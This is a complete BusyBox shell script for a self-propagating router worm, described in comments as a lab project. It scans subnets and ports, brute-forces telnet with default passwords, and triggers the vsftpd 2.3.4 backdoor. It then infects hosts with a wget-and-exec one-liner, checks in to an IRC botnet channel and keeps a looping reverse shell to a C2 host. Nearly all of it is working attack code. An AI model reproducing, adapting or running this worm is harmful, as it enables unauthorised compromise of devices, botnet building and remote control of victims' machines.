#!/bin/sh
# scan.sh — self-propagating worm for BusyBox/Buildroot routers


# ----- configuration -----
PORTS="20 21 22 23 25 53 80 443 5000 8080 8899"    # ports probed during discovery
HTTP_PORT="8899"      		# worm payload server (C2 + infected bots)
IRC_PORT="5000"       		# C2 check-in listener
REV_PORT="4444"       		# C2 reverse-shell catcher
WORM_DIR="/tmp/worm"  		# payload install path on victims
ROLE_FILE="/tmp/device-role.txt" # infection vector tag (telnet|vsftpd)
input="passwords.txt" # optional external wordlist
AP_OUT="/tmp/aps.txt"
HOST_OUT="/tmp/hosts.txt"
TMP_IPS="/tmp/scan_ips.$$"
IRC_CHAN="#botnet"
#could be atext file but just so its self contained simple lab project afterall
DEFAULT_PASSWORDS="12345 toor password password1 root admin123 default letmein changeme admin qwerty"  

#was going to have console be here too but it was too buggy
main() {
    agent_mode "$@"
}

#created a folder as a lock method so only one run on a machine like a mutex in C++
acquire_lock() {
    if ! mkdir /tmp/.wormlock 2>/dev/null; then
        pid=$(cat /tmp/.wormlock/pid 2>/dev/null)
        # stale lock from a dead run?
        if [ -z "$pid" ] || ! kill -0 "$pid" 2>/dev/null; then
            rm -rf /tmp/.wormlock
            mkdir /tmp/.wormlock 2>/dev/null || return 1
        else
            return 1   
        fi
    fi
    echo $$ > /tmp/.wormlock/pid
    return 0
}
#remove on close
cleanup() { rm -f "$TMP_IPS"; rm -rf /tmp/.wormlock 2>/dev/null; }
trap cleanup EXIT
trap 'cleanup; exit 130' INT
trap 'cleanup; exit 143' TERM


# THIS IS THE MAIN THE ORDER OF FUNCTION CALLS AND STEPS OF THE script
#||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||
#DOes the 5 sections
agent_mode(){
    acquire_lock || exit 0
    : > "$AP_OUT"
    : > "$HOST_OUT"
	
	echo "Starting.."
    # 1. Run all detection of network 
    detect_wifi
    find_subnets "$@"
    detect_nc
	
    # 2. Run Wi-Fi and host scans in parallel (Used to take forever until I learned how to parrllel)
    scan_aps   > "${AP_OUT}.log"   2>&1 &
    scan_hosts > "${HOST_OUT}.log" 2>&1 &
    wait

    cat "${AP_OUT}.log"
    cat "${HOST_OUT}.log"
    rm -f "${AP_OUT}.log" "${HOST_OUT}.log"

    # 3. worm layer: find C2, serve ourselves, announce 
    find_c2
    OWN_HOSTS="$MY_IP $C2_LIST"                    
    C2_SHELL_HOST=$(echo "$C2_LIST" | awk '{print $1}')
	
	#4.possible reverse shell if target with ftp exploit
    rev_shell_daemon
	
	#still 3 worm layer
    start_httpd
    irc_notify "[ONLINE] bot connected from ${MY_IP:-unknown}"

    # 5. Run follow-ups in order (spread)
    followup_aps
    followup_hosts
}


# ---------------------------------------------------------
# step 1 helpers: wifi detection & ap scanning
# ---------------------------------------------------------
#Never really tested this just use a txt file 
# find a wireless adapter directly from sysfs 

# find a wireless adapter from sysfs and pick an available scan tool
detect_wifi() {
    # detect first wireless interface (phy80211 = modern, wireless = legacy)
    WIFI_IF=""
    for d in /sys/class/net/*; do
        if [ -e "$d/phy80211" ] || [ -d "$d/wireless" ]; then
            WIFI_IF="${d##*/}"
            break
        fi
    done

    # pick whichever wifi tool buildroot compiled in (or use test file override)
    TOOL="none"
    if [ -n "$AP_TEST_FILE" ]; then
        TOOL="iw"
    elif [ -n "$WIFI_IF" ]; then
        ifconfig "$WIFI_IF" up 2>/dev/null || ip link set dev "$WIFI_IF" up 2>/dev/null

        if   command -v iw      >/dev/null 2>&1; then TOOL="iw"
        elif command -v iwlist  >/dev/null 2>&1; then TOOL="iwlist"
        elif command -v wpa_cli >/dev/null 2>&1; then TOOL="wpa_cli"
        fi
    fi
}

# run the detected wifi tool and normalize output into bssid|signal|ssid rows
scan_aps() {
    echo "=== [1/5] Local Wi-Fi Access Points ==="
    : > "$AP_OUT"

    if [ "$TOOL" = "none" ]; then
        echo "No wireless interface or scan tool (iw/iwlist/wpa_cli) found."
        return
    fi

    # parse tool output into bssid|signal|ssid, then dedupe by bssid once at the end
    case "$TOOL" in
        iw)
            # use mock text file if set; otherwise run live scan (idk if it works)
            if [ -n "$AP_TEST_FILE" ]; then cat "$AP_TEST_FILE"
            else iw dev "$WIFI_IF" scan 2>/dev/null || iw dev "$WIFI_IF" scan dump 2>/dev/null
            fi | awk '
                # each ap starts with "BSS <mac>(on wlan0)"; flush previous ap before starting next
                /^BSS /   { if (b) print b "|" s "|" (id ? id : "(hidden)"); b=$2; sub(/\(.*/,"",b); s="N/A"; id="" }
                /signal:/ { s=$2 }
                /SSID:/   { id=$0; sub(/^[ \t]*SSID:[ \t]*/,"",id) }  # keep spaces inside ssid
                END       { if (b) print b "|" s "|" (id ? id : "(hidden)") }
            ' ;;
        iwlist)
            iwlist "$WIFI_IF" scan 2>/dev/null | awk '
                # same block-flushing pattern as iw, matched to iwlist labels
                /Address:/      { if (b) print b "|" s "|" (id ? id : "(hidden)"); b=$NF; s="N/A"; id="" }
                /Signal level=/ { s=$0; sub(/^.*level=/,"",s); sub(/ .*/,"",s) }
                /ESSID:/        { id=$0; sub(/^.*ESSID:"/,"",id); sub(/"$/,"",id) }
                END             { if (b) print b "|" s "|" (id ? id : "(hidden)") }
            ' ;;
        wpa_cli)
            # trigger async scan, wait briefly, then read results
            wpa_cli -i "$WIFI_IF" scan >/dev/null 2>&1
            sleep 3
            wpa_cli -i "$WIFI_IF" scan_results 2>/dev/null | awk '
                # rejoin cols 5+ so ssids with spaces stay whole
                $1 ~ /:/ { id=""; for(i=5;i<=NF;i++) id=(id?id" ":"")$i; print $1 "|" $3 "|" (id ? id : "(hidden)") }
            ' ;;
    esac | awk -F'|' '!seen[$1]++' > "$AP_OUT"

    [ -s "$AP_OUT" ] && cat "$AP_OUT" || echo "(No APs found)"
}

# ---------------------------------------------------------
# step 2 helpers: subnet discovery, host sweep & port scan
# ---------------------------------------------------------

# grab our own ip, then build the list of /24 subnets to sweep
find_subnets() {
    # grab own ipv4 (try ip first, fall back to busybox ifconfig)
    MY_IP=$(ip -4 addr show 2>/dev/null | awk '/inet / && !/127\.0\.0\.1/ {split($2,a,"/"); print a[1]; exit}')
    [ -z "$MY_IP" ] && MY_IP=$(ifconfig 2>/dev/null | awk '/inet / && !/127\.0\.0\.1/ {sub(/addr:/,"",$2); print $2; exit}')

    # use manual args if passed; otherwise auto-discover
    SUBNETS="$*"
    if [ -z "$SUBNETS" ]; then
        SUBNETS="${MY_IP%.*}"  #strip last octet)

        # pull other private subnets (10.x, 172.16-31.x, 192.168.x) from routing table
        if command -v ip >/dev/null 2>&1; then
            ROUTED=$(ip route show 2>/dev/null | awk '
                $1 ~ /^(10\.[0-9]+|172\.(1[6-9]|2[0-9]|3[01])|192\.168)\.[0-9]+\.[0-9]+\// {
                    split($1, a, "/"); split(a[1], o, ".")
                    print o[1] "." o[2] "." o[3]
                }')
            SUBNETS="$SUBNETS $ROUTED"
        fi

        # probe 3 hops out to catch upstream private gateways/subnets
        if command -v traceroute >/dev/null 2>&1; then
            HOPS=$(traceroute -n -m 3 -w 1 -q 1 1.1.1.1 2>/dev/null | awk '
                NR > 1 {
                    for (i = 2; i <= NF; i++)
                        if ($i ~ /^(10\.[0-9]+|172\.(1[6-9]|2[0-9]|3[01])|192\.168)\.[0-9]+\.[0-9]+$/) {
                            split($i, o, ".")
                            print o[1] "." o[2] "." o[3]
                        }
                }')
            SUBNETS="$SUBNETS $HOPS"
        fi

        # drop blank entries and duplicates
        SUBNETS=$(printf '%s\n' $SUBNETS | awk 'NF && !seen[$0]++')
    fi

    if [ -z "$SUBNETS" ]; then
        echo "Could not detect any subnet. Example: ./scan.sh 192.168.137"
        exit 1
    fi
}

# check whether netcat exists
detect_nc() {
    HAS_NC=0; NC_Z=0
    if command -v nc >/dev/null 2>&1; then
        HAS_NC=1
        nc -h 2>&1 | grep -q -- '-z' && NC_Z=1
    fi
}

# probe one tcp port and print its number if open
probe_port() {
    if [ "$NC_Z" -eq 1 ]; then
        nc -z -w 1 "$1" "$2" >/dev/null 2>&1 && echo "$2"
    else
        # close stdin immediately 
        nc -w 1 "$1" "$2" </dev/null >/dev/null 2>&1 && echo "$2"
    fi
}

# test all target tcp ports in parallel on one ip and return a  list
scan_ports() {
    target_ip="$1"
    tmp_ports="/tmp/ports_${target_ip}.tmp"
    : > "$tmp_ports"

    if [ "$HAS_NC" -eq 1 ]; then
        for p in $PORTS; do
            probe_port "$target_ip" "$p" >> "$tmp_ports" &
        done
        wait
    fi

    # collapse open ports onto one line and strip the trailing space
    if [ -s "$tmp_ports" ]; then
        open=$(sort -n "$tmp_ports" | tr '\n' ' ')
        echo "${open% }"
    else
        echo "none"
    fi
    rm -f "$tmp_ports"
}

# discover active hosts across all target subnets and record ip|mac|ports
scan_hosts() {
    echo ""
    echo "=== [2/5] Active Network Hosts (Self: ${MY_IP:-unknown}) ==="
    : > "$HOST_OUT"

    for SUBNET in $SUBNETS; do
        echo "Scanning ${SUBNET}.1 - ${SUBNET}.254..."
        : > "$TMP_IPS"

        # ping sweep in parallel batches of 25
        i=1
        while [ "$i" -le 254 ]; do
            ( ping -c 1 -W 1 "${SUBNET}.${i}" >/dev/null 2>&1 && echo "${SUBNET}.${i}" >> "$TMP_IPS" ) &
            [ $((i % 25)) -eq 0 ] && wait
            i=$((i + 1))
        done
        wait

        # merge kernel arp table 
        if [ -r /proc/net/arp ]; then
            awk -v p="${SUBNET}." 'NR>1 && index($1,p)==1 && $3!="0x0" && $4!="00:00:00:00:00:00" {print $1}' \
                /proc/net/arp >> "$TMP_IPS"
        fi

        # resolve macs and scan ports in parallel batches 
        count=0
        for IP in $(sort -u "$TMP_IPS"); do
            (
                MAC=$(awk -v ip="$IP" '$1==ip && $4!="00:00:00:00:00:00" {print $4; exit}' /proc/net/arp 2>/dev/null)
                [ "$IP" = "$MY_IP" ] && MAC="(self)"
                [ -z "$MAC" ]        && MAC="routed/N/A"  

                echo "${IP}|${MAC}|$(scan_ports "$IP")" >> "$HOST_OUT"
            ) &
            count=$((count + 1))
            [ $((count % 5)) -eq 0 ] && wait
        done
        wait
    done

    # sort final output 
    if [ -s "$HOST_OUT" ]; then
        sort -u "$HOST_OUT" > "${HOST_OUT}.tmp" && mv "${HOST_OUT}.tmp" "$HOST_OUT"
        cat "$HOST_OUT"
    else
        echo "(No hosts found)"
    fi
}



# ---------------------------------------------------------
# worm layer step 3: C2 discovery, self-serving, IRC, payloads
# ---------------------------------------------------------

# C2 identification: the IRC listener (5000) is a precise C2 signature --
# only the C2 opens it. Fall back to the payload port (8899) if no IRC host
# was seen (bots also serve 8899, so that path may select a peer bot --
# degraded but usually still functional for propagation).
find_c2() {
    echo "=== [3/5] worm layer ==="
    C2_LIST=""
    [ -s "$HOST_OUT" ] || return
    # carve IPs whose port list contains EXACTLY $IRC_PORT (field-split
    # first, == compare: substring match would confuse 80 with 8080)
    C2_LIST=$(awk -F'|' -v want="$IRC_PORT" '
        { n=split($3, p, " "); for (i=1; i<=n; i++) if (p[i]==want) { print $1; break } }
    ' "$HOST_OUT")
    # only spend the weaker signature if the strong one found nothing
    [ -z "$C2_LIST" ] && C2_LIST=$(awk -F'|' -v want="$HTTP_PORT" '
        { n=split($3, p, " "); for (i=1; i<=n; i++) if (p[i]==want) { print $1; break } }
    ' "$HOST_OUT")
}


#serve the script folder to victms and they wget it 
start_httpd() {
    SCRIPT_NAME=$(basename "$0")
    SCRIPT_DIR=$(cd "$(dirname "$0")" 2>/dev/null && pwd)
    [ -z "$SCRIPT_DIR" ] && SCRIPT_DIR="$PWD"

    # skip if something is already listening
    if netstat -ltn 2>/dev/null | grep -q ":${HTTP_PORT} "; then
        return
    fi
    httpd -f -p "$HTTP_PORT" -h "$SCRIPT_DIR" >/dev/null 2>&1 &
}


# minimal irc connection complete transaction 
irc_packet() {
	sleep 1
    printf 'NICK %s\r\nUSER %s 0 * :%s\r\n' "$1" "$1" "$1"
    sleep 1
    printf 'PRIVMSG %s :%s\r\n' "$IRC_CHAN" "$2"
    sleep 1
    printf 'QUIT\r\n'
    sleep 1
}

#sends the irc message to c2 
irc_notify() {
    [ -z "$C2_LIST" ] && return
    NICK="bot-$(echo "${MY_IP:-unknown}" | tr '.' '-')"
    for c2 in $C2_LIST; do
        irc_packet "$NICK" "$1" | nc -q 2 "$c2" "$IRC_PORT" 2>/dev/null ||
        irc_packet "$NICK" "$1" | nc "$c2" "$IRC_PORT" 2>/dev/null
    done
}
# ---------------------------------------------------------
# reverse shell step 4: reconnects forever, busybox -e optional
# ---------------------------------------------------------

#fifo feeds shell stdin whatever arrives from C2 goes into /bin/sh
#and output goes back to c2 
rev_shell_once() {
    h="$1"; p="$2"
    f="/tmp/.rs.$$.fifo"
    rm -f "$f"; mkfifo "$f" || return 1
    ( echo "[CONNECTED][RSHELL] bot=$(hostname) ip=${MY_IP:-unknown} time=$(date)"
      /bin/sh 2>&1 < "$f" ) | nc "$h" "$p" > "$f"
    rm -f "$f"
}

#reconnect loop uses a c2 and discovered vsftpd role 
#not routers only the target that had the ftp exploit
rev_shell_daemon() {
    echo "=== [4/5] rvshell layer ==="
    echo "[DBG] $(date) host='$C2_SHELL_HOST' role='$(cat "$ROLE_FILE" 2>/dev/null)'" >> /tmp/rsdebug
    [ -n "$C2_SHELL_HOST" ] || return
    # only boxes owned via the vsftpd exploit run the reverse-shell daemon
    grep -qs '^vsftpd$' "$ROLE_FILE" || return
    ( while :; do
          rev_shell_once "$C2_SHELL_HOST" "$REV_PORT"
          sleep 10
      done ) >/dev/null 2>&1 &
}


# ---------------------------------------------------------
# step 5 helpers: follow-up actions on saved scan results
# ---------------------------------------------------------

# returns: 0 = success, 1 = failure
telnet_login() {
    telnet_session "$1" "${2:-root}" "${3:-root}" "${4:-23}" | grep -q "AUTH_OK"
}

# iterate over discovered aps 
#could add stuff here idk 
followup_aps() {
    echo ""
    echo "=== [5/5] Follow-Up Actions ==="
    echo "[AP Follow-Up]"

    AP_COUNT=0
    while IFS='|' read -r BSSID SIG SSID; do
        [ -n "$BSSID" ] || continue
        AP_COUNT=$((AP_COUNT + 1))
        echo "  -> AP #$AP_COUNT: '$SSID' ($BSSID) signal=${SIG} dBm"
        # add custom per-ap action here
    done < "$AP_OUT"

    [ "$AP_COUNT" -eq 0 ] && echo "  (No APs to process)"
}



# interact with remote hosts based on which ports responded
followup_hosts() {
    echo "[Host Follow-Up]"
	FPIDS=""

    while IFS='|' read -r IP MAC OPEN_PORTS || [ -n "$IP" ]; do
		#filters
        [ -z "$IP" ] && continue
        [ "$IP" = "$MY_IP" ] && continue
        [ "$OPEN_PORTS" = "none" ] && continue
        case " $OWN_HOSTS " in *" $IP "*) continue ;; esac
        case " $OPEN_PORTS " in *" 8899 "*)
            echo "  -> [SKIP] $IP already infected (serving worm on 8899)"
            continue ;;
        esac
		
		#per ip port action loop
        (
            for p in $OPEN_PORTS; do
                (
                  case "$p" in
                        21)
                            # ftpd found: try the vsftpd 2.3.4 backdoor
                            infect_vsftpd "$IP"
                            ;;
                        23)
                            infect_telnet "$IP"
                            ;;
						#not really used might be for victim website and target?
                        80|8080)
                            REPLY=$(wget -qO- -T 2 "http://${IP}:${p}/" 2>/dev/null | head -n 1)
                            echo "  -> [Not used rn] HTTP ${IP}:${p} replied: ${REPLY:-(no body)}"
                           ;;
                        *)
                            echo "  -> [Not used rn] ${IP}:${p} open (no custom action defined)"
                            ;;
                    esac
                ) &
            done
            wait
        ) </dev/null &
		FPIDS="$FPIDS $!"
    done < "$HOST_OUT"

    for fp in $FPIDS; do wait "$fp" 2>/dev/null; done 
    echo "Done."
}


# the one-liner executed on a freshly owned box
# mark it (root:root) pull a copy of this script and launch it
infect_cmd() {
    role="${1:-generic}"
    SRC=$(echo "$C2_LIST" | awk '{print $1}')
    [ -n "$SRC" ] || SRC="${MY_IP}"
    echo "mkdir -p ${WORM_DIR}; echo '${role}' > ${ROLE_FILE}; nohup sh -c 'wget -q -O ${WORM_DIR}/${SCRIPT_NAME} http://${SRC}:8899/${SCRIPT_NAME} && exec sh ${WORM_DIR}/${SCRIPT_NAME}' >/dev/null 2>&1 & exit"
}

# credentials to try
#checks for file first then default 
get_passwords() {
    if [ -r "$input" ]; then
        tr -d '\r' < "$input"
    else
        echo "$DEFAULT_PASSWORDS"
    fi
}

# telnet login and session
telnet_session() {
    ip="$1"; user="$2"; pass="$3"; port="${4:-23}"; cmd="${5:-}"
    (
        sleep 0.3
        printf '%s\n' "$user"
        sleep 0.3
        printf '%s\n' "$pass"
        sleep 0.8
        [ -n "$cmd" ] && { printf '%s\n' "$cmd"; sleep 1.5; }
        printf 'echo "AUTH""_OK"; exit\n'
        sleep 0.5
    ) | telnet "$ip" "$port" 2>&1
}

#attack on telnet simple dictionary 
infect_telnet() {
    IP="$1"
    echo "  -> Trying Telnet $IP..."

    # root:root means we (or another copy) already own it
    if telnet_login "$IP" root root; then
        echo "  -> [ALREADY INFECTED] $IP (root:root) - checking in"
        irc_notify "[CHECKIN] ${MY_IP} reached already-infected ${IP}"
        return 0
    fi

    # dictionary attack based on default or txt file
    for user in root admin ""; do
        for word in $(get_passwords); do
            if telnet_login "$IP" "$user" "$word"; then
                echo "  -> [OK] $IP creds ${user:-<none>}:$word - infecting..."
                telnet_session "$IP" "$user" "$word" 23 "$(infect_cmd telnet)" >/dev/null 2>&1
                irc_notify "[INFECTED] ${MY_IP} -> ${IP} via telnet (${user:-anon}:${word})"
                return 0
            fi
        done
    done

    echo "  -> $IP telnet login failed."
    return 1
}

#exploit the 2.3.4 backdoor username contains :)
#then connect to port 6200 for shell and deliver script
infect_vsftpd() {
    IP="$1"
    echo "  -> Trying vsftpd 2.3.4 backdoor on $IP:21..."

    # trigger the backdoor
    (
        sleep 1
        printf 'USER backdoored:)\r\n'
        sleep 1
        printf 'PASS whatever\r\n'
        sleep 1
    ) | nc -w 3 "$IP" 21 >/dev/null 2>&1
    sleep 1

    # use the root shell on 6200 verify with a split marker, then infect
    out="$(
        (
            sleep 1
            printf 'echo "VSFTPD_""PWNED"\n'
            sleep 1
            printf '%s\n' "$(infect_cmd vsftpd)"
            sleep 2
        ) | nc -w 4 "$IP" 6200 2>&1
    )"
    if printf '%s\n' "$out" | grep -q "VSFTPD_PWNED"; then
        echo "  -> [OK] $IP backdoor shell obtained - infecting..."
        irc_notify "[INFECTED] ${MY_IP} -> ${IP} via vsftpd 2.3.4 backdoor"
        return 0
    fi
    echo "  -> $IP vsftpd backdoor failed."
    return 1
}

# main execute
main "$@"